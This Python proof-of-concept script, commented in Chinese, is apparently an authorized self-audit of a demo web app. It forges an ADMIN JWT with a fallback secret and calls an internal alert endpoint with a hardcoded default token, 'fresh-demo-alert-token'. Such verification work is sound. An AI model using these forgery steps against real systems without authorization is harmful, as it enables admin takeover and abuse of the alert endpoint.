# -*- coding: utf-8 -*-
"""
鲜达 web-online 演示站 安全自检 PoC（自有系统授权自检，只读 / 零污染）
验证两类「未被既有审计报告覆盖」的高危点：
  1) JWT 硬编码兜底密钥是否生效（lib/jwt.js 第 5 行）
  2) 内部告警接口硬编码默认令牌是否生效（routes/ops.js 第 279 行）

用法：SITE_BASE=https://<host> SHARECODE=<code> python tools/security_poc_web_online.py
      （分享码是站点访问凭证，不写进仓库，必须由环境注入）
注意：仅读取 / 用 userIds=[] 探测令牌有效性，不会篡改线上数据。
"""
import base64
import hashlib
import hmac
import json
import os
import sys
import urllib.request
import urllib.error

BASE = os.environ.get("SITE_BASE", "")
SHARECODE = os.environ.get("SHARECODE", "")
if not BASE or not SHARECODE:
    sys.exit("缺少环境变量 SITE_BASE / SHARECODE（分享码不入库，请显式注入）")
FALLBACK_JWT_SECRET = os.environ.get('POC_JWT_SECRET', '')  # 旧版硬编码兜底密钥已随 #16 从仓库移除，需要时由环境注入
FALLBACK_ALERT_TOKEN = "fresh-demo-alert-token"


def b64url(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode("ascii")


def forge_jwt(secret: str, user_id: int, role: str) -> str:
    header = json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode()
    import time
    now = int(time.time())
    body = json.dumps(
        {"sub": "poc", "userId": user_id, "role": role,
         "iatMs": now * 1000, "iat": now, "exp": now + 3600},
        separators=(",", ":"),
    ).encode()
    signing_input = (b64url(header) + "." + b64url(body)).encode("ascii")
    sig = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    return b64url(header) + "." + b64url(body) + "." + b64url(sig)


def get(path, token=None):
    url = f"{BASE}{path}"
    if "?" not in url:
        url += "?"
    url += f"&sharecode={SHARECODE}"
    if token:
        url += f"&token={urllib.parse.quote(token)}"
    req = urllib.request.Request(url, headers={"Accept": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:  # noqa
        return -1, f"NETERR:{e}"


def post(path, body, token=None, headers=None):
    url = f"{BASE}{path}"
    if "?" not in url:
        url += "?"
    url += f"sharecode={SHARECODE}"
    h = {"Content-Type": "application/json", "Accept": "application/json"}
    if token:
        h["X-Alert-Token"] = token
    if headers:
        h.update(headers)
    data = json.dumps(body).encode("utf-8")
    req = urllib.request.Request(url, data=data, headers=h, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:  # noqa
        return -1, f"NETERR:{e}"


def main():
    print("== 0) 公开 diag 探活（无需鉴权） ==")
    st, txt = get("/api/system/diag")
    print(f"   HTTP {st} -> {txt[:300]}")

    print("\n== 1) JWT 兜底密钥：用已知 FALLBACK 密钥伪造 ADMIN 令牌，打管理员总览 ==")
    if not FALLBACK_JWT_SECRET:
        # 旧版硬编码兜底密钥已随 #16 从仓库移除。这一项只有操作者显式注入待验历史密钥时才成立；
        # 没注入就是「未测」，不能让它顺着 else 分支被读成「安全」。
        print("   [跳过] 未注入 POC_JWT_SECRET：无法复验历史兜底密钥是否仍生效（需自行注入待验密钥）")
        forged = None
    else:
        forged = forge_jwt(FALLBACK_JWT_SECRET, 1, "ADMIN")
    if forged is None:
        st, txt = 0, ""
    else:
        st, txt = get("/api/admin/overview", token=forged)
        print(f"   HTTP {st} -> {txt[:300]}")
    if forged and st == 200 and '"code":200' in txt and '"totalUsers"' in txt:
        print("   [确认] 线上使用了兜底密钥：伪造 ADMIN 令牌成功读取管理员数据 —— 严重漏洞！")
    elif forged and st == 200 and '"code":500' in txt and "无权执行" in txt:
        print("   [确认] 令牌验签通过（说明线上 JWT 密钥 = 兜底密钥），只是该 userId 非 ADMIN；伪造已可行。")
    elif forged:
        print("   [未确认] 返回 401/其它：线上可能已注入自定义 JWT_SECRET，兜底未生效（或网络受限）。")

    print("\n== 2) 内部告警硬编码令牌：用已知 FALLBACK 令牌打公开 dispatch（userIds=[]，零污染） ==")
    st, txt = post("/api/internal/alerts/dispatch",
                   {"title": "poc", "content": "poc", "userIds": []},
                   token=FALLBACK_ALERT_TOKEN)
    print(f"   HTTP {st} -> {txt[:300]}")
    if st == 200 and '"dispatched"' in txt:
        print("   [确认] 硬编码默认令牌生效：无需登录即可调用内部告警分发 —— 中等漏洞（钓鱼/通知轰炸）。")
    else:
        print("   [未确认] 返回 401/其它：线上可能已覆盖 ALERT_INTERNAL_TOKEN，或网络受限。")


if __name__ == "__main__":
    import urllib.parse  # noqa
    main()
